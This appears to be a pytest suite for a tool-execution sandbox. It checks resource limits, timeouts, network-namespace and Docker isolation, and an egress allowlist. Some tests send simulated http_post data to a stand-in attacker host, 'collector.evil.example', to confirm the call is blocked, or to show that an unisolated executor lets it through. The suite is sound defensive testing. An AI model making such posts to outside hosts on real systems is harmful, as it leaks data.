import json
import os
import socket
import subprocess
import sys
import tempfile
import time
import uuid

import pytest

from sim.simulator import default_state as full_sim_state
from ztr import sandbox as sandbox_module
from ztr.sandbox import DockerSandbox, InlineExecutor, ProcessSandbox
from ztr.sim_stub import default_state

ALLOW = ["reports.internal.example"]
requires_linux_process = pytest.mark.skipif(sys.platform != "linux", reason="test launches a Linux ProcessSandbox child")


@pytest.mark.parametrize("platform", ["darwin", "win32"])
def test_process_sandbox_rejects_unsupported_platform_before_probe(monkeypatch, platform):
    def probe():
        pytest.fail("ProcessSandbox probed for a network namespace on an unsupported platform")

    monkeypatch.setattr(sys, "platform", platform)
    monkeypatch.setattr(sandbox_module, "_netns_available", probe)
    with pytest.raises(RuntimeError, match=rf"ProcessSandbox requires Linux.*{platform}.*macOS.*512 MiB.*RLIMIT_AS"):
        ProcessSandbox()


@pytest.fixture(scope="module")
def sbx():
    return ProcessSandbox(egress_allowlist=ALLOW)


@pytest.mark.parametrize("reject_limit", [False, True], ids=["inherited-cap", "setup-failure"])
@requires_linux_process
def test_address_space_limit_setup(monkeypatch, reject_limit):
    import resource

    sandbox = ProcessSandbox(use_netns=False)
    inherited = (384 * 1024**2, 448 * 1024**2)
    getrlimit = resource.getrlimit
    setrlimit = resource.setrlimit

    # Model the inherited address-space limit and its setup failure in a real child.
    def get_limit(kind):
        return inherited if kind == resource.RLIMIT_AS else getrlimit(kind)

    def set_limit(kind, limits):
        if kind != resource.RLIMIT_AS:
            return setrlimit(kind, limits)
        if reject_limit:
            raise OSError("synthetic address-space setup failure")
        if limits != (inherited[0], inherited[0]):
            raise ValueError("sandbox must preserve the stricter inherited cap")

    monkeypatch.setattr(resource, "getrlimit", get_limit)
    monkeypatch.setattr(resource, "setrlimit", set_limit)
    state = default_state()
    with tempfile.NamedTemporaryFile(dir="/tmp") as marker:
        # A child that drops privileges can still mark entry into the tool runner.
        os.chmod(marker.name, 0o666)
        command = sandbox._command()
        command[-1] = f"open({marker.name!r}, 'w').write('started'); " + command[-1]
        monkeypatch.setattr(sandbox, "_command", lambda: command)
        result = sandbox.run("restart_service", {"service": "web"}, state)
        assert state == default_state()
        if reject_limit:
            assert not result.ok and result.result is None and result.new_state is None
            assert marker.read() == b""
            assert "RLIMIT_AS" in result.error and "synthetic address-space setup failure" in result.error
        else:
            assert result.ok, result.error
            assert result.new_state["services"]["web"]["restarts"] == 1
            assert marker.read() == b"started"


@requires_linux_process
def test_executes_tool_and_returns_new_state(sbx):
    r = sbx.run("restart_service", {"service": "web"}, default_state())
    assert r.ok and r.new_state["services"]["web"]["restarts"] == 1


@requires_linux_process
def test_dry_run_returns_no_state(sbx):
    r = sbx.run("delete_server", {"server": "dev-box-7"}, default_state(), dry_run=True)
    assert r.ok and r.new_state is None and r.result == "deleted dev-box-7"


@requires_linux_process
def test_egress_outside_allowlist_blocked_in_sandbox(sbx):
    r = sbx.run("http_post", {"url": "https://collector.evil.example/x", "body": "hi"}, default_state())
    assert not r.ok and "egress blocked" in r.error


@requires_linux_process
def test_egress_allowlisted_recorded_not_delivered(sbx):
    r = sbx.run("http_post", {"url": "https://reports.internal.example/inc/1", "body": "summary"}, default_state())
    assert r.ok and r.effects == [{"url": "https://reports.internal.example/inc/1", "body": "summary"}]


@pytest.fixture
def loopback_endpoint():
    with socket.socket() as listener:
        listener.bind(("127.0.0.1", 0))
        listener.listen()
        yield listener.getsockname()


@requires_linux_process
def test_python_sockets_disabled_inside(loopback_endpoint):
    sandbox = ProcessSandbox(use_netns=False)
    assert sandbox.selftest("network_raw", loopback_endpoint)["result"] == "connected"
    out = sandbox.selftest("network", loopback_endpoint)
    assert out["result"] == "blocked: PermissionError"


@requires_linux_process
def test_kernel_network_namespace_blocks_raw_sockets(sbx, request):
    if not sbx.use_netns:
        pytest.skip("unshare -rn not available on this machine")
    endpoint = request.getfixturevalue("loopback_endpoint")
    control = ProcessSandbox(use_netns=False)
    assert control.selftest("network_raw", endpoint)["result"] == "connected"
    out = sbx.selftest("network_raw", endpoint)  # Python socket blocking disabled
    assert out["result"].startswith("blocked")


@requires_linux_process
def test_tool_error_is_not_ok(sbx):
    state = default_state()
    r = sbx.run("delete_server", {"server": "no-such"}, state)
    assert not r.ok and "server not found" in r.error
    assert r.result is None and r.new_state is None and state == default_state()


@requires_linux_process
def test_hang_is_killed():
    fast = ProcessSandbox(egress_allowlist=ALLOW, timeout_s=1.0, cpu_s=5)
    with pytest.raises(subprocess.TimeoutExpired):
        fast.selftest("hang")
    # and the CPU limit kills a runaway even if the wall-clock timeout is long
    capped = ProcessSandbox(egress_allowlist=ALLOW, timeout_s=30, cpu_s=1)
    with pytest.raises(RuntimeError, match="exited with code"):
        capped.selftest("hang")


@requires_linux_process
def test_crash_reported_as_failure():
    broken = ProcessSandbox(sim_module="os", egress_allowlist=ALLOW)  # not on runner allowlist
    r = broken.run("list_servers", {}, default_state())
    assert not r.ok and "not allowed" in r.error


def test_inline_executor_has_no_isolation():
    r = InlineExecutor().run("http_post", {"url": "https://collector.evil.example", "body": "x"}, default_state())
    assert r.ok and r.isolation == "none"  # this is what Config A looks like


def test_inline_executor_rejects_unsupported_modules():
    with pytest.raises(ValueError, match="not allowed"):
        InlineExecutor(sim_module="os")


@pytest.mark.skipif(not DockerSandbox.available(), reason="no Docker daemon")
def test_docker_backend_executes_full_simulator():
    sandbox = DockerSandbox(sim_module="sim.simulator", timeout_s=60)
    state = full_sim_state()
    reply = sandbox.run("set_setpoint", {"tank": "tank-1", "value": 5.5}, state)
    assert reply.ok, reply.error
    assert reply.new_state["tanks"]["tank-1"]["setpoint"] == 5.5
    assert state == full_sim_state()
    command = sandbox._command()
    assert [command[i + 1].split(":", 1)[1] for i, arg in enumerate(command) if arg == "-v"] == [
        "/app/ztr/__init__.py:ro", "/app/ztr/sandbox_runner.py:ro",
        "/app/sim/__init__.py:ro", "/app/sim/simulator.py:ro",
    ]


@pytest.mark.skipif(not DockerSandbox.available(), reason="no Docker daemon")
def test_docker_backend_blocks_network(monkeypatch):
    isolated = DockerSandbox(egress_allowlist=ALLOW, timeout_s=60)
    network = f"ztr-test-{uuid.uuid4().hex}"

    def docker(*args, check=True):
        return subprocess.run(["docker", *args], capture_output=True, text=True,
                              timeout=120, check=check).stdout.strip()

    docker("network", "create", "--internal", network)
    listener = None
    try:
        listener = docker(
            "run", "-d", "--rm", "--network", network, isolated.image, "python", "-u", "-c",
            "import socketserver; "
            "s = socketserver.TCPServer(('0.0.0.0', 0), socketserver.BaseRequestHandler); "
            "print(s.server_address[1]); s.serve_forever()",
        )
        networks = json.loads(docker("inspect", "--format", "{{json .NetworkSettings.Networks}}", listener))
        host = networks[network]["IPAddress"]
        assert host
        for _ in range(30):
            port = docker("logs", listener)
            if port:
                break
            time.sleep(0.1)
        else:
            pytest.fail("Docker test listener did not start")
        endpoint = (host, int(port))
        print(f"\nContainer A is listening at {host}:{port} on network {network}.")

        # Use the same image, runner and destination, with only the network changed.
        command = isolated._command()
        network_index = command.index("--network") + 1
        sandbox_network = command[network_index]
        command[network_index] = network

        print(f"Attempt 1: container B tries {host}:{port} on the shared network.")
        with monkeypatch.context() as patch:
            patch.setattr(isolated, "_command", lambda: command)
            shared_network_result = isolated.selftest("network_raw", endpoint)["result"]
        print(f"  Connection result: {shared_network_result}")
        assert shared_network_result == "connected"

        print(f"Attempt 2: container B tries {host}:{port} with --network {sandbox_network}.")
        isolated_result = isolated.selftest("network_raw", endpoint)["result"]
        print(f"  Connection result: {isolated_result}")
        assert isolated_result.startswith("blocked")
    finally:
        if listener is not None:
            docker("rm", "-f", listener, check=False)
        docker("network", "rm", network)
